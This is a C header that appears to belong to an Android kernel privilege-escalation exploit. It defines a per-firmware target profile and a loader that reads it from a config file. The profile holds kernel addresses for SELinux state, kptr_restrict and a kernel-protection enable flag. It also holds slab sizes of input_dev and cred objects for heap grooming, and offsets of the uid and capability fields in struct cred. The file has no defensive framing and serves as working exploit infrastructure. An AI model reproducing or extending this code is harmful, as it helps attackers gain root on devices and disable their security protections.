#ifndef S26U_PROFILE_H
#define S26U_PROFILE_H
#include <stdio.h>
#include <string.h>
#include <stdlib.h>
#include <ctype.h>

struct s26u_profile {
    char release[256];
    unsigned long long site_slide_input;
    unsigned long long site_cred;
    unsigned long long site_paranoid;
    unsigned long long addr_selinux_state;
    unsigned long long addr_kptr_restrict;
    unsigned long long addr_kdp_enable;
    unsigned long long addr_creds_hash;
    unsigned long long input_dev_req;
    unsigned long long input_dev_alloc;
    unsigned long long cred_req;
    unsigned long long cred_alloc;
    unsigned long long signal_struct_size;
    unsigned int dev_evbit;
    unsigned int dev_swbit;
    unsigned int dev_swstate;
    unsigned int dev_num;
    unsigned int dev_max;
    unsigned int dev_vals;
    unsigned int cred_uid;
    unsigned int cred_euid;
    unsigned int cred_fsuid;
    unsigned int cred_cap_inh;
    unsigned int cred_cap_prm;
    unsigned int cred_cap_eff;
    unsigned int cred_cap_bset;
    unsigned int cred_cap_amb;
};

static struct s26u_profile g_prof = {
    .release = "",
    .site_slide_input = 0,
    .site_cred = 0,
    .site_paranoid = 0,
    .addr_selinux_state = 0,
    .addr_kptr_restrict = 0,
    .addr_kdp_enable = 0,
    .addr_creds_hash = 0,
    .input_dev_req = 1592ULL,
    .input_dev_alloc = 2048ULL,
    .cred_req = 184ULL,
    .cred_alloc = 192ULL,
    .signal_struct_size = 1120ULL,
    .dev_evbit = 0x28,
    .dev_swbit = 0xc8,
    .dev_swstate = 0x1c0,
    .dev_num = 0x5e0,
    .dev_max = 0x5e4,
    .dev_vals = 0x5e8,
    .cred_uid = 0x8,
    .cred_euid = 0x18,
    .cred_fsuid = 0x20,
    .cred_cap_inh = 0x30,
    .cred_cap_prm = 0x38,
    .cred_cap_eff = 0x40,
    .cred_cap_bset = 0x48,
    .cred_cap_amb = 0x50,
};

static inline void s26u_profile_set_defaults(void) {
    /* defaults from compiled header (current build) */
    strncpy(g_prof.release, S26U_DEFAULT_RELEASE, sizeof(g_prof.release)-1);
    g_prof.site_slide_input = SITE_SLIDE_INPUT_DEF;
    g_prof.site_cred = SITE_CRED_DEF;
    g_prof.site_paranoid = SITE_PARANOID_DEF;
    g_prof.addr_selinux_state = ADDR_SELINUX_STATE_DEF;
    g_prof.addr_kptr_restrict = ADDR_KPTR_RESTRICT_DEF;
    g_prof.addr_kdp_enable = ADDR_KDP_ENABLE_DEF;
    g_prof.addr_creds_hash = ADDR_CREDS_HASH_DEF;
    g_prof.input_dev_req = INPUT_DEV_REQ_DEF;
    g_prof.input_dev_alloc = INPUT_DEV_ALLOC_DEF;
    g_prof.cred_req = CRED_REQ_DEF;
    g_prof.cred_alloc = CRED_ALLOC_DEF;
    g_prof.signal_struct_size = SIGNAL_STRUCT_SIZE_DEF;
    g_prof.dev_evbit = DEV_EVBIT_DEF;
    g_prof.dev_swbit = DEV_SWBIT_DEF;
    g_prof.dev_swstate = DEV_SWSTATE_DEF;
    g_prof.dev_num = DEV_NUM_DEF;
    g_prof.dev_max = DEV_MAX_DEF;
    g_prof.dev_vals = DEV_VALS_DEF;
    g_prof.cred_uid = CRED_UID_DEF;
    g_prof.cred_euid = CRED_EUID_DEF;
    g_prof.cred_fsuid = CRED_FSUID_DEF;
    g_prof.cred_cap_inh = CRED_CAP_INH_DEF;
    g_prof.cred_cap_prm = CRED_CAP_PRM_DEF;
    g_prof.cred_cap_eff = CRED_CAP_EFF_DEF;
    g_prof.cred_cap_bset = CRED_CAP_BSET_DEF;
    g_prof.cred_cap_amb = CRED_CAP_AMB_DEF;
}

static inline unsigned long long s26u_parse_ull(const char *v) {
    return strtoull(v, NULL, 0);
}

static inline int s26u_profile_load(const char *path) {
    FILE *f = fopen(path, "r");
    if (!f) return -1;
    char line[512];
    while (fgets(line, sizeof(line), f)) {
        char *eq = strchr(line, '=');
        if (!eq || line[0] == '#') continue;
        *eq = 0;
        char *k = line;
        char *v = eq + 1;
        /* trim */
        while (*k && isspace((unsigned char)*k)) k++;
        char *ke = k + strlen(k); while (ke > k && isspace((unsigned char)ke[-1])) *--ke = 0;
        while (*v && isspace((unsigned char)*v)) v++;
        char *ve = v + strlen(v); while (ve > v && isspace((unsigned char)ve[-1])) *--ve = 0;
        if (!*k) continue;
        if (strcmp(k, "release") == 0) strncpy(g_prof.release, v, sizeof(g_prof.release)-1);
        else if (strcmp(k, "site_slide_input") == 0) g_prof.site_slide_input = s26u_parse_ull(v);
        else if (strcmp(k, "site_cred") == 0) g_prof.site_cred = s26u_parse_ull(v);
        else if (strcmp(k, "site_paranoid") == 0) g_prof.site_paranoid = s26u_parse_ull(v);
        else if (strcmp(k, "addr_selinux_state") == 0) g_prof.addr_selinux_state = s26u_parse_ull(v);
        else if (strcmp(k, "addr_kptr_restrict") == 0) g_prof.addr_kptr_restrict = s26u_parse_ull(v);
        else if (strcmp(k, "addr_kdp_enable") == 0) g_prof.addr_kdp_enable = s26u_parse_ull(v);
        else if (strcmp(k, "addr_creds_hash") == 0) g_prof.addr_creds_hash = s26u_parse_ull(v);
        else if (strcmp(k, "input_dev_req") == 0) g_prof.input_dev_req = s26u_parse_ull(v);
        else if (strcmp(k, "input_dev_alloc") == 0) g_prof.input_dev_alloc = s26u_parse_ull(v);
        else if (strcmp(k, "cred_req") == 0) g_prof.cred_req = s26u_parse_ull(v);
        else if (strcmp(k, "cred_alloc") == 0) g_prof.cred_alloc = s26u_parse_ull(v);
        else if (strcmp(k, "signal_struct_size") == 0) g_prof.signal_struct_size = s26u_parse_ull(v);
        else if (strcmp(k, "dev_evbit") == 0) g_prof.dev_evbit = (unsigned)s26u_parse_ull(v);
        else if (strcmp(k, "dev_swbit") == 0) g_prof.dev_swbit = (unsigned)s26u_parse_ull(v);
        else if (strcmp(k, "dev_swstate") == 0) g_prof.dev_swstate = (unsigned)s26u_parse_ull(v);
        else if (strcmp(k, "dev_num") == 0) g_prof.dev_num = (unsigned)s26u_parse_ull(v);
        else if (strcmp(k, "dev_max") == 0) g_prof.dev_max = (unsigned)s26u_parse_ull(v);
        else if (strcmp(k, "dev_vals") == 0) g_prof.dev_vals = (unsigned)s26u_parse_ull(v);
        else if (strcmp(k, "cred_uid") == 0) g_prof.cred_uid = (unsigned)s26u_parse_ull(v);
        else if (strcmp(k, "cred_euid") == 0) g_prof.cred_euid = (unsigned)s26u_parse_ull(v);
        else if (strcmp(k, "cred_fsuid") == 0) g_prof.cred_fsuid = (unsigned)s26u_parse_ull(v);
        else if (strcmp(k, "cred_cap_inh") == 0) g_prof.cred_cap_inh = (unsigned)s26u_parse_ull(v);
        else if (strcmp(k, "cred_cap_prm") == 0) g_prof.cred_cap_prm = (unsigned)s26u_parse_ull(v);
        else if (strcmp(k, "cred_cap_eff") == 0) g_prof.cred_cap_eff = (unsigned)s26u_parse_ull(v);
        else if (strcmp(k, "cred_cap_bset") == 0) g_prof.cred_cap_bset = (unsigned)s26u_parse_ull(v);
        else if (strcmp(k, "cred_cap_amb") == 0) g_prof.cred_cap_amb = (unsigned)s26u_parse_ull(v);
    }
    fclose(f);
    return 0;
}
#endif
